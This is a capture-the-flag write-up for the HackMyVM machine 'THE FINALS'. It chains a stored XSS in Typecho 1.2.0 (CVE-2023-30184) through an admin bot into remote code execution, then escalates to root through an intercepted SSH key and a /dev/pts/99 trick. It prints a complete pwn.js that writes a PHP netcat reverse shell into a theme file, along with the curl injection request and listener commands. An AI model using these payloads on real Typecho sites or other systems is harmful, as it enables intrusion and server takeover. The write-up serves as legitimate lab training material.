# THE FINALS — HackMyVM CTF Writeup

**Difficulty:** Medium  
**Author:** shalopai  
**Tags:** Stored XSS, RCE, PHP, Typecho, CVE-2023-30184, Privesc

---

## Reconnaissance

### ARP Scan

```
4 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 240
_____________________________________________________________________________
  IP            At MAC Address     Count     Len  MAC Vendor / Hostname
-----------------------------------------------------------------------------
 172.20.10.2     60:ff:9e:e3:71:c4      1      60  AzureWave Technology Inc.
 172.20.10.3     08:00:27:45:88:e5      1      60  PCS Systemtechnik GmbH     ← target
 172.20.10.1     2e:c2:53:59:66:64      2     120  Unknown vendor
```

### Nmap

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.3
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 42:a7:04:bb:da:b5:8e:71:7a:89:ff:a4:60:cd:4d:29 (ECDSA)
|_  256 37:32:71:ca:3f:11:41:b4:d7:90:1e:c9:7f:e8:bc:20 (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Unix))
|_http-server-header: Apache/2.4.62 (Unix)
|_http-title: THE FINALS
| http-methods:
|_  Potentially risky methods: TRACE
MAC Address: 08:00:27:45:88:E5 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
```

Two open ports: SSH and HTTP. Starting with the web.

---

## Web Enumeration

Opening `http://172.20.10.3` redirects to `/blog/`. The site is called **"THE FINALS Update Tracker"** and runs **Typecho 1.2.0** (visible in the page source). The page source also reveals the hostname `thefinals.hmv`:
![alt text](image-1.png)
```html
<!-- 使用url函数转换相关路径 -->
<link rel="stylesheet" href="http://thefinals.hmv/blog/usr/themes/default/normalize.css">
```

Adding it to `/etc/hosts`:

```bash
echo '172.20.10.3 thefinals.hmv' | sudo tee -a /etc/hosts
```

![alt text](image.png)

Apache has **directory listing** enabled on `/js/` and other directories. Nothing critical there, but confirms a misconfigured server.

The blog has two posts. The first one reads:

> *"We want to improve the arena with real pro players. Never hackers like CNS. Please leave any thoughts, suggestions you have. Our Staff will check them regularly here."*

This is a strong hint: **staff regularly checks comments** — there is a bot.

---

## CVE-2023-30184 — Stored XSS in Typecho 1.2.0

**Vulnerability:** The `url` parameter in the comment form is not sanitized and is rendered directly into the HTML `href` attribute, allowing Stored XSS injection.

**Endpoint:** `POST /blog/index.php/archives/4/comment`

The XSS payload goes into the `url` field:
![alt text](image-2.png)
```
http://sh.shalopai.com/"></a><script/src="http://172.20.10.5:8080/pwn.js"></script><a/href="#
```


> **Note:** Typecho checks the `Referer` header. Without it, the server returns `403 — "The source of comments is wrong."` The correct `Referer` must match the post URL.

```bash
curl -X POST 'http://172.20.10.3/blog/index.php/archives/4/comment' \
  -H 'Referer: http://172.20.10.3/blog/index.php/archives/4/' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'author=visitor' \
  --data-urlencode 'mail=visitor@test.com' \
  --data-urlencode 'url=http://x.x.com/"></a><script src="http://172.20.10.5:8080/pwn.js"></script><a href="#' \
  --data-urlencode 'text=X'
```

---

## Exploitation: XSS → RCE via Theme Editor

### Attack Chain

```
Stored XSS in comment url
    → Admin bot opens manage-comments.php
    → Browser executes pwn.js
    → fetch() to theme-editor with admin session cookies
    → PHP reverse shell written into 404.php
    → Trigger 404 page
    → Shell as apache
```

### Debugging the Theme Editor

Using debug requests (injecting `fetch()` beacons to our HTTP server), we discovered:

- The bot visits `http://thefinals.hmv/blog/admin/manage-comments.php`
- The CSRF token is **not** in `input[name="_"]` — it's embedded in the form `action` URL:
  ```
  http://thefinals.hmv/blog/index.php/action/themes-edit?_=dbba6a4a8e221e3b900fca1b5fbe0a87
  ```
- The file field is named `edit`, not `file`
- The correct POST endpoint is `/blog/index.php/action/themes-edit`

### Final pwn.js

```javascript
function oubaDirectPwn() {
    const path = window.location.pathname;
    let targetUrl = path.includes("manage-comments.php")
        ? path.replace('manage-comments.php', 'theme-editor.php?theme=default&file=404.php')
        : '/blog/admin/theme-editor.php?theme=default&file=404.php';

    const ifrAttr = "<iframe id='ouba_frame' src='" + targetUrl + "' width='0' height='0' style='display:none'></iframe>";
    document.body.innerHTML += ifrAttr;

    const ifr = document.getElementById('ouba_frame');
    let done = false;

    ifr.onload = function() {
        if (!done) {
            try {
                const frameDoc = ifr.contentWindow.document;
                const area = frameDoc.getElementById('content');
                const btns = frameDoc.getElementsByTagName('button');

                if (area && btns.length > 1) {
                    const revShell = "<?php proc_close(proc_open('nohup rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.100.1 4444 >/tmp/f &', array(), $foo)); ?>\n";
                    area.value = revShell + area.value;

                    btns[1].click();
                    done = true;
                }
            } catch (e) {}
        }
    };
}
oubaDirectPwn();
```
(Thanks a lot to setyanoegraha for publishing this script)
https://github.com/setyanoegraha/hackmyvm-writeups/blob/main/machines/Thefinals/thefinals.md
### Waiting for the Bot

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — serve pwn.js
cd /tmp && python3 -m http.server 8080
```

The admin bot automatically visits the comments page every minute:

![alt text](image-3.png)
HTTP server confirms the bot fetched our script:

```
172.20.10.3 - - [01/Dec/2026 10:38:05] "GET /pwn.js HTTP/1.1" 200 -
```

### Shell Received

After the bot executed the JS, the reverse shell was written to `404.php`. Triggering it:

```bash
curl 'http://thefinals.hmv/blog/usr/themes/default/404.php'
```

```
Connection received on 172.20.10.3 43697
/bin/sh: can't access tty; job control turned off
/var/www/html/blog/usr/themes/default $ id
uid=102(apache) gid=103(apache) groups=82(www-data),103(apache)
```

---

## Lateral Movement: apache → scotty

### Process Enumeration

```
2564 scotty  0:00 /usr/bin/python3 /home/scotty/cns_boardcast/main.py
```

A script running as `scotty` caught our attention. Checking the logs:

```bash
cat /var/log/scotty-main.log
```

```
Broadcast to eth0 192.168.11.255:1337
Broadcast to eth0 192.168.11.255:1337
Broadcast to eth0 192.168.11.255:1337
```

The `scotty` process is **broadcasting something over UDP to port 1337**. We set up a listener to intercept it:

```bash
nc -ulvp 1337
```

```
connect to [::ffff:172.20.10.3]:1337 from [::ffff:172.20.10.3]:45377
LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRq
RUFBQUFBQ0c1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwp...
```

It's **base64-encoded data**. Decoding it:

```bash
echo "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K..." | base64 -d > /tmp/id_rsa
chmod 600 /tmp/id_rsa
cat /tmp/id_rsa
```

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACA1wn094phOqsfbo+o3CBYiN3xA16ymKSbX2UY32x/AEwAAAJgDc/YUA3P2
FAAAAAtzc2gtZWQyNTUxOQAAACA1wn094phOqsfbo+o3CBYiN3xA16ymKSbX2UY32x/AEw
AAAECv7kfeoXOQCi5CRIWdHiDT5upKyY3vQxAlKmxEQzRZLDXCfT3imE6qx9uj6jcIFiI3
fEDXrKYpJtfZRjfbH8ATAAAAEnJvb3RAdGhlZmluYWxzLmhtdgECAw==
-----END OPENSSH PRIVATE KEY-----
```

The comment says `root@thefinals.hmv` — this is the **root SSH key**. However, SSH as root may be restricted. The key works for `scotty`:

```bash
ssh -i /tmp/id_rsa scotty@172.20.10.3
```

```
thefinals:~$
```

### User Flag

```bash
thefinals:/home$ ls -la
drwxr-sr-x  2 june   users  4096 Apr  3  2025 june
drwx------  4 scotty users  4096 Apr 23 2025 scotty
drwx------  4 staff  users  4096 Apr  3  2025 staff

thefinals:/home/june$ cat user.flag
```

```
flag{4b5d61daf3e2e5ba57019f617012ad0919c2a6c29e11912aeadef2820be8f298}
```

---

## Privilege Escalation: scotty → root

### SUID Enumeration

```bash
find / -type f -perm -4000 -exec ls -la {} \; 2>/dev/null
```

```
-rwsr-xr-x  1 root root  199632 /usr/bin/sudo
-rwx-----x  1 root root      51 /sbin/secret   ← interesting
```

The file `/sbin/secret` has execute-only permissions (no read). Running it via `sudo`:

```bash
sudo /sbin/secret
```

```
/sbin/secret: line 2: can't create /dev/pts/99: Permission denied
```

The script internally tries to write to `/dev/pts/99` and fails because we are on `/dev/pts/0`.

### TTY /dev/pts/99 Trick

The solution: spawn **98 background Python PTY processes** to consume slots `/dev/pts/1` through `/dev/pts/98`, then spawn one more to land on `/dev/pts/99`.

```bash
for i in $(seq 1 97); do python3 -c 'import pty; pty.spawn("/bin/sh")' & done
sleep 1
python3 -c 'import pty; pty.spawn("/bin/sh")'
```

```bash
~ $ tty
/dev/pts/99
```

Now running the secret script:

```bash
~ $ sudo /sbin/secret
root:p8RuoQGTtlKLAjuF1Tpy5wX
```

### Database Access

The password is for the MariaDB root account:

```bash
mysql -u root -pp8RuoQGTtlKLAjuF1Tpy5wX
```

```sql
MariaDB [(none)]> SHOW DATABASES;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| secret             |
| sys                |
| test               |
| typecho_db         |
+--------------------+

MariaDB [(none)]> USE secret;
MariaDB [secret]> SELECT * FROM user;
+----+----------+-------------------------+
| id | username | password                |
+----+----------+-------------------------+
|  1 | root     | BvIpFDyB4kNbkyqJGwMzLcK |
+----+----------+-------------------------+
```

### Root Shell

```bash
thefinals:~$ su root
Password: BvIpFDyB4kNbkyqJGwMzLcK
```

```bash
~ # cat /root/root.flag
```

```
 _____      __   __      ______
/\  __\    /\ "-.\ \    /\  ___\
\ \ \___   \ \ \-.  \   \ \___  \
 \ \____\   \ \_\\"\_\   \ \_____\
  \/____/    \/_/ \/_/    \/_____/

flag{8c5daa407626d218e962041dd8fd8f37913e56e32a6f06725da403175be0b9ff}
```

---

## Flags

| Flag | Value |
|------|-------|
| user.flag | `flag{4b5d61daf3e2e5ba57019f617012ad0919c2a6c29e11912aeadef2820be8f298}` |
| root.flag | `flag{8c5daa407626d218e962041dd8fd8f37913e56e32a6f06725da403175be0b9ff}` |

---

## Full Attack Chain

```
Nmap → Typecho 1.2.0 on /blog/
    → CVE-2023-30184 Stored XSS in comment url parameter
    → Admin bot triggers JS on manage-comments.php
    → fetch() to theme-editor with admin session
    → PHP reverse shell written to 404.php
    → RCE as apache
    → nc -ulvp 1337 intercepts scotty UDP broadcast
    → Base64 decoded → SSH private key (root@thefinals.hmv)
    → SSH as scotty → user.flag
    → sudo /sbin/secret requires /dev/pts/99
    → Spawn 98 PTYs → land on /dev/pts/99
    → Password from MariaDB secret.user table
    → su root → root.flag
```